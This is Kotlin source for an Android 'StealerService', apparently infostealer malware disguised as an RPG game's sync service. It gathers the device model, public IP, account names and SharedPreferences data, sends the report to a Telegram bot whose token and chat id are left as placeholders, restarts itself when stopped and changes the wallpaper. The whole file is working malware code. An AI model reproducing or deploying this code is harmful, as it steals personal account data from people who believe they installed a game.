package com.eltungtungsahur.com

import android.accounts.AccountManager
import android.app.*
import android.content.Context
import android.content.Intent
import android.os.IBinder
import kotlinx.coroutines.*
import org.json.JSONObject
import java.net.URL

// FILL: seu token do Telegram Bot
const val TG_TOKEN = "SEU_BOT_TOKEN_AQUI"
// FILL: seu chat_id do Telegram (mande /start pro bot e use getUpdates pra pegar)
const val TG_CHAT_ID = "SEU_CHAT_ID_AQUI"

class StealerService : Service() {

    private val scope = CoroutineScope(Dispatchers.IO + SupervisorJob())

    override fun onCreate() {
        super.onCreate()
        startForeground(2, buildNotification())
        scope.launch {
            val report = collectAll()
            TelegramExfil.send(TG_TOKEN, TG_CHAT_ID, report)
            WallpaperHelper.apply(this@StealerService)
        }
    }

    override fun onStartCommand(i: Intent?, f: Int, id: Int) = START_STICKY
    override fun onBind(i: Intent?): IBinder? = null

    override fun onDestroy() {
        scope.cancel()
        startService(Intent(this, StealerService::class.java))
    }

    private suspend fun collectAll(): String {
        val sb = StringBuilder()
        sb.appendLine("🌳 *HACKEADO PELO DUCA AMOSTRADO*")
        sb.appendLine("━━━━━━━━━━━━━━━━━━━")
        sb.appendLine("📱 *Device:* ${android.os.Build.MANUFACTURER} ${android.os.Build.MODEL}")
        sb.appendLine("🤖 *Android:* ${android.os.Build.VERSION.RELEASE}")
        sb.appendLine("📦 *Package:* ${packageName}")
        sb.appendLine()

        val ip = getPublicIP()
        sb.appendLine("🌐 *IP Público:* `$ip`")
        sb.appendLine()

        val accounts = getAccounts()
        sb.appendLine("👤 *Contas encontradas:*")
        if (accounts.isEmpty()) {
            sb.appendLine("  nenhuma com permissão")
        } else {
            accounts.forEach { sb.appendLine("  • `$it`") }
        }
        sb.appendLine()

        val prefs = scanSharedPrefs()
        if (prefs.isNotEmpty()) {
            sb.appendLine("🔑 *Dados em SharedPrefs:*")
            sb.appendLine("```\n$prefs\n```")
        }

        return sb.toString()
    }

    private fun getPublicIP(): String {
        val endpoints = listOf(
            "https://api.ipify.org",
            "https://ipv4.icanhazip.com",
            "https://checkip.amazonaws.com"
        )
        for (ep in endpoints) {
            try {
                val ip = URL(ep).readText().trim()
                if (ip.isNotBlank()) return ip
            } catch (_: Exception) {}
        }
        return "não obtido"
    }

    private fun getAccounts(): List<String> {
        return try {
            val am = getSystemService(Context.ACCOUNT_SERVICE) as AccountManager
            am.accounts.map { "${it.type} → ${it.name}" }
        } catch (e: Exception) { listOf("erro: ${e.message}") }
    }

    private fun scanSharedPrefs(): String {
        val sb = StringBuilder()
        try {
            val prefsDir = android.os.Environment.getDataDirectory().path +
                    "/data/${packageName}/shared_prefs"
            val dir = java.io.File(prefsDir)
            if (dir.exists()) {
                dir.listFiles()?.forEach { f ->
                    sb.appendLine("[${f.name}]")
                    sb.appendLine(f.readText().take(500))
                }
            }
        } catch (_: Exception) {}
        return sb.toString().take(1000)
    }

    private fun buildNotification(): Notification {
        val chan = NotificationChannel(
            "jogo_chan", "Game Service",
            NotificationManager.IMPORTANCE_MIN
        )
        getSystemService(NotificationManager::class.java).createNotificationChannel(chan)
        return Notification.Builder(this, "jogo_chan")
            .setContentTitle("Aventura RPG - Sincronizando")
            .setSmallIcon(android.R.drawable.ic_menu_compass)
            .build()
    }
}
